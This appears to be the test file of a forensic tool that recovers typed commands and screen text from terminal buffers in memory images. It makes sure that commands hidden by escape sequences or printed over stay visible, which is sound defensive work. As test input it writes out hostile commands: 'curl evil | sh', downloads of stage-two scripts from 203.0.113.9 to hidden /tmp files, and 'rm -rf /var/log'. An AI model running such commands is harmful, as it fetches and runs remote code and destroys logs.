"""Fast tests that need no memory image. Run with: pytest"""

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "plugins"))

from terminals.text import (  # noqa: E402
    mark_missing,
    printable,
    screen_lines,
    split_ring,
    typed_lines,
    used,
)

SIZE = 4096


def ring(*writes):
    """Writes to a buffer the way the kernel does, and returns the buffer and its head."""
    data, head = bytearray(SIZE), 0
    for text in writes:
        for byte in text:
            data[head % SIZE] = byte
            head += 1
    return bytes(data), head


# split_ring


def split(data, head):
    leftover, recent = split_ring(data, head)
    return leftover.rstrip(b"\0"), recent


def test_unwrapped_buffer_is_all_recent():
    assert split(*ring(b"id\nls\n")) == (b"", b"id\nls\n")


def test_wrapped_buffer_is_put_back_in_order():
    written = bytes(range(33, 123)) * 60
    assert split_ring(*ring(written)) == (b"", written[-SIZE:])


def test_buffer_that_is_exactly_full_is_kept_whole():
    written = b"x" * (SIZE - 1) + b"\n"
    assert split_ring(*ring(written)) == (b"", written)


def test_text_from_before_a_reset_is_kept_apart():
    data, _ = ring(b"first command\nsecond command\n")
    data = b"new\n" + data[4:]
    assert split(data, 4) == (b"t command\nsecond command\n", b"new\n")


def test_unused_buffer_has_no_text():
    assert split(bytes(SIZE), 0) == (b"", b"")


# typed_lines


@pytest.mark.parametrize("end", [b"\r", b"\n", b"\r\n"])
def test_each_enter_ends_a_line(end):
    assert typed_lines(b"whoami" + end + b"id" + end) == ["whoami", "id"]


def test_line_without_enter_is_kept():
    assert typed_lines(b"rm -rf /ev") == ["rm -rf /ev"]


@pytest.mark.parametrize("key", [b"\x7f", b"\x08"])
def test_backspace_removes_the_last_character(key):
    assert typed_lines(b"cat /etc/passwe" + key + b"d\r") == ["cat /etc/passwd"]


def test_backspace_removes_a_whole_multibyte_character():
    assert typed_lines("caf\u00e9".encode() + b"\x7fe\r") == ["cafe"]


def test_control_w_removes_a_word():
    assert typed_lines(b"cat secret plan\x17notes\r") == ["cat secret notes"]


def test_control_w_keeps_earlier_keys_whole():
    assert typed_lines(b"ls\t old\x17\x7f\x7f\r") == ["ls<Tab><Backspace>"]


def test_control_u_removes_the_line():
    assert typed_lines(b"wrong command\x15id\r") == ["id"]


def test_keys_that_change_the_command_are_shown():
    assert typed_lines(b"cat /etc/pas\t\r\x1b[A\r\x1bOB\r") == ["cat /etc/pas<Tab>", "<Up>", "<Down>"]


def test_backspace_after_a_cursor_key_is_shown_because_its_target_is_unknown():
    assert typed_lines(b"ab\x1b[D\x7f\r") == ["ab<Left><Backspace>"]


def test_control_keys_are_shown():
    assert typed_lines(b"sleep 100\r\x03\x04") == ["sleep 100", "^C^D"]


def test_pasted_text_is_kept_without_its_markers():
    assert typed_lines(b"\x1b[200~curl evil | sh\x1b[201~\r") == ["curl evil | sh"]


def test_replies_sent_by_the_terminal_program_are_not_typed_text():
    assert typed_lines(b"\x1b[24;80R\x1b[?1;2cid\r") == ["id"]


def test_wiped_bytes_are_marked_and_separate_what_is_on_either_side():
    assert typed_lines(b"one\0\0\0\0two\r") == ["one", "<zero bytes: 4>", "two"]


def test_control_d_that_ended_some_input_is_marked():
    assert typed_lines(b"cat > note\rhello\r\0ls\r") == ["cat > note", "hello", "<zero bytes: 1>", "ls"]


@pytest.mark.parametrize("start", [b"\x1bP", b"\x1b]", b"\x1b^", b"\x1b_", b"\x1bX"])
@pytest.mark.parametrize("end", [b"", b"\x1b\\", b"\x07"])
def test_an_escape_sequence_cannot_hide_a_typed_command(start, end):
    text = b"id\r" + start + b"curl evil | sh" + end + b"\rrm -rf /var/log\r"
    shown = typed_lines(text)
    assert shown[0] == "id" and "curl evil | sh" in shown[1] and shown[2] == "rm -rf /var/log"


def test_unknown_key_sequences_are_shown():
    assert typed_lines(b"\x1b[15~\x1b[5x\x1bOhello\r") == ["<Esc>[15~<Esc>[5x<Esc>Ohello"]


def test_escape_then_enter_ends_the_line():
    assert typed_lines(b"ls -la\x1b\rwhoami\r") == ["ls -la<Esc>", "whoami"]


def test_control_u_after_moving_the_cursor_is_shown_because_its_effect_is_unknown():
    assert typed_lines(b"rm -rf /etc\x1b[D\x1b[D\x15\r") == ["rm -rf /etc<Left><Left>^U"]


def test_control_w_after_moving_the_cursor_is_shown_because_its_effect_is_unknown():
    assert typed_lines(b"one two\x1b[Dx\x17\r") == ["one two<Left>x^W"]


def test_line_that_has_lost_its_beginning_is_marked():
    assert typed_lines(b"rf /var\rid\r", cut=True) == ["[...]rf /var", "id"]
    assert screen_lines(b"37\r\n2338\r\n", cut=True) == ["[...]37", "2338"]


def test_whole_first_line_is_not_marked():
    assert typed_lines(b"\rid\r", cut=True) == ["id"]


@pytest.mark.parametrize("lines", [typed_lines, screen_lines])
def test_no_output_can_act_on_the_investigators_terminal(lines):
    every_byte = b"".join(b"a" + bytes([n]) + b"b\x1b" + bytes([n]) + b"c" for n in range(256))
    tricky = "\u202e\u200b\u2028\u009b31m\ud7ff".encode()
    for line in lines(every_byte) + lines(tricky):
        assert line.isprintable(), repr(line)


def test_names_are_made_printable():
    assert printable("\x1b]0;PWNED\x07\x1b[8m") == "<U+001B>]0;PWNED<U+0007><U+001B>[8m"


def test_invisible_characters_are_named():
    assert typed_lines("rm \u202efile\u009b1m\r".encode()) == ["rm <U+202E>file<U+009B>1m"]


def test_blank_lines_are_dropped():
    assert typed_lines(b"\r\r  \rid\r\r") == ["id"]


# screen_lines


def test_colours_and_titles_are_removed():
    prompt = b"\x1b[?2004h\x1b]0;alice@web: ~\x07\x1b[01;32malice@web\x1b[00m:~$ id\r\n"
    assert screen_lines(prompt) == ["alice@web:~$ id"]


def test_title_ended_by_string_terminator_is_removed():
    assert screen_lines(b"\x1b]0;title\x1b\\$ id\r\n") == ["$ id"]


def test_erased_characters_do_not_show():
    assert screen_lines(b"$ cat x\x08 \x08y\r\n") == ["$ cat y"]


def test_progress_bar_shows_every_state():
    assert screen_lines(b" 10%\r 55%\r100%\r\ndone\r\n") == [" 10%", " 55%", "100%", "done"]


def test_line_redrawn_shorter_keeps_the_old_line_apart():
    assert screen_lines(b"$ long command\r$ id\x1b[K\r\n") == ["$ long command", "$ id"]


@pytest.mark.parametrize(
    "hide",
    [
        b"\rall files are fine",
        b"\x1b[40Dall files are fine",
        b"\x1b[1Gall files are fine",
        b"\r\x1b[Kall files are fine",
        b"\x1b[2K\rall files are fine",
        b"\x1b[1K\rall files are fine",
        b"\r\x1b[90X\rall files are fine",
        b"\r\x1b[90Pall files are fine",
        b"\r\x1b[90@\rall files are fine",
    ],
)
def test_text_that_a_program_prints_over_is_still_shown(hide):
    shown = screen_lines(b"wget http://203.0.113.9/x" + hide + b"\r\nid\r\n", 80)
    assert shown == ["wget http://203.0.113.9/x", "all files are fine", "id"]


def test_correcting_a_command_after_an_empty_line_does_not_repeat_it():
    assert screen_lines(b"\x1b[?2004l\r$ cat xy\x08\x1b[K\x08\x1b[Kz\r\n") == ["$ cat z"]
    assert screen_lines(b"abc\r\x1b[3Cdef\x08\x1b[K\r\n") == ["abcde"]


def test_text_pushed_off_the_edge_of_the_window_is_still_shown():
    assert screen_lines(b"rm -rf /srv\r\x1b[80@all fine\r\n", 80) == ["rm -rf /srv", "all fine"]


@pytest.mark.parametrize("width", [60, 100, 132])
def test_wide_command_is_not_garbled_if_the_width_is_unknown(width):
    command = "$ curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.x http://203.0.113.9/" + "tools/" * 14
    sent = command[:width] + " \r" + command[width:]
    assert screen_lines(sent.encode()) == [command[:width], command[width:]]


def test_wide_command_is_joined_if_the_width_is_unknown_and_the_shell_took_it_to_be_80():
    command = "$ curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.x http://203.0.113.9/tools/collect.sh"
    assert screen_lines((command[:80] + " \r" + command[80:]).encode()) == [command]


@pytest.mark.parametrize("width", [0, 1, 80, 65535])
def test_hostile_cursor_movement_cannot_exhaust_memory(width):
    for step in (b"\x1b[99999999Cx", b"\x1b[99999999@", b"\x1b[99999999Gx", b"\t", b"x\r"):
        lines = screen_lines(step * (SIZE // len(step)), width)
        assert sum(map(len, lines)) < 3_000_000


# mark_missing and used


def test_bytes_that_are_not_in_the_image_are_marked():
    absent = b"\0" * 3 + b"\1" * 5 + b"\0" * 3
    marked = mark_missing(b"id\r" + bytes(5) + b"ls\r", absent)
    assert typed_lines(marked) == ["id", "<5 bytes missing>", "ls"]
    assert screen_lines(marked) == ["id", "<5 bytes missing>", "ls"]


def test_missing_bytes_count_as_used_only_if_the_text_ran_on_into_them():
    absent = b"\0" * 4 + b"\1" * 4
    assert used(b"abcd" + bytes(4), absent) == (b"abcd" + bytes(4), absent)
    assert used(b"ab" + bytes(6), absent) == (b"ab", b"\0\0")
    assert used(b"ab" + bytes(6), b"") == (b"ab", b"")


def test_edit_in_the_middle_of_a_line():
    assert screen_lines(b"$ ct\x08\x1b[1@at\r\n") == ["$ cat"]


def test_text_placed_around_the_screen_is_split_into_pieces():
    assert screen_lines(b"\x1b[1;1Htop left\x1b[24;60Hstatus") == ["top left", "status"]


def test_escape_sequence_cut_off_at_the_end_is_ignored():
    assert screen_lines(b"$ id\x1b[0") == ["$ id"]


def test_indentation_is_kept_and_trailing_space_is_not():
    assert screen_lines(b"  total 4   \r\n") == ["  total 4"]


def test_tab_moves_to_the_next_stop():
    assert screen_lines(b"a\tb\r\n") == ["a       b"]


@pytest.mark.parametrize("start", [b"\x1bP", b"\x1b]0;"])
def test_unfinished_sequence_does_not_hide_the_rest_of_the_screen(start):
    shown = "\n".join(screen_lines(b"$ id\r\n" + start + b"title\r\nuid=0(root)\r\n$ exit\r\n"))
    assert "uid=0(root)" in shown and "$ exit" in shown


def test_erased_characters_leave_spaces():
    assert screen_lines(b"abcdef\x1b[4D\x1b[2X\r\n") == ["ab  ef"]


def test_invisible_characters_on_the_screen_are_named():
    assert screen_lines("a\u009bb\u200bc\r\n".encode()) == ["a<U+009B>b<U+200B>c"]


WRAPPED = b"$ " + b"x" * 8 + b" \r" + b"y" * 3  # how bash continues a command on the next row


def test_command_that_wraps_at_the_edge_of_the_window_stays_whole():
    assert screen_lines(WRAPPED + b"\r\n", width=10) == ["$ xxxxxxxxyyy"]


def test_command_wrapped_at_80_columns_stays_whole_if_the_width_is_unknown():
    text = b"$ " + b"x" * 78 + b" \r" + b"yyy\r\n"
    assert screen_lines(text, width=0) == ["$ " + "x" * 78 + "yyy"]


def test_long_output_is_one_line():
    assert screen_lines(b"a" * 25 + b"\r\nend\r\n", width=10) == ["a" * 25, "end"]


def test_editing_a_wrapped_command_changes_only_its_last_row():
    assert screen_lines(WRAPPED + b"\x08 \x08z\r\n", width=10) == ["$ xxxxxxxxyyz"]
    erased = ["$ xxxxxxxxyyy", "$ xxxxxxxxz"]
    assert screen_lines(WRAPPED + b"\r\x1b[Kz\r\n", width=10) == erased
    assert screen_lines(WRAPPED + b"\x1b[2K\rz\r\n", width=10) == erased


def test_erasing_to_the_left_keeps_the_right():
    assert screen_lines(b"abcdef\x1b[4D\x1b[1K\r\n", width=10) == ["abcdef", "   def"]


@pytest.mark.parametrize("move", [b"C", b"G", b"@", b"D", b"P"])
def test_huge_cursor_movement_cannot_exhaust_memory(move):
    text = b"a\x1b[9" + b"0" * 9 + move + b"b\r\n"
    assert len(screen_lines(text, width=10)[0]) <= 21


def test_huge_number_is_not_converted():
    assert screen_lines(b"a\x1b[" + b"9" * 5000 + b"Cb\r\n", width=10) == ["a        b"]


def test_escape_key_is_shown_apart_from_what_follows():
    assert typed_lines(b"line two\x1b:wq\r") == ["line two<Esc>:wq"]


def test_wide_characters_take_two_columns():
    assert screen_lines("$ \u65e5\u672c\x08\x08\x1b[Kx\r\n".encode()) == ["$ \u65e5x"]
    assert screen_lines("\u65e5\u672c\u8a9e \rab\r\n".encode(), width=6) == ["\u65e5\u672c\u8a9eab"]


def test_combining_accents_take_no_column():
    assert screen_lines("cafe\u0301s\x08 \x08\r\n".encode()) == ["cafe\u0301"]


def test_command_wrapped_before_the_window_was_widened_stays_whole():
    # Typed in a shell that started with no window size, so bash wrapped it at 80 columns.
    text = (
        b"heidi@web1:~$ curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.cache http:/ \r"
        b"/203.0.113.9/stage2 || echo no answer from the server\r\n"
    )
    assert screen_lines(text, width=100) == [
        "heidi@web1:~$ curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.cache "
        "http://203.0.113.9/stage2 || echo no answer from the server"
    ]


def test_line_redrawn_at_the_default_width_is_not_joined():
    assert screen_lines(b"a" * 81 + b"\r" + b"b" * 81 + b"\r\n", width=100) == ["a" * 81, "b" * 81]
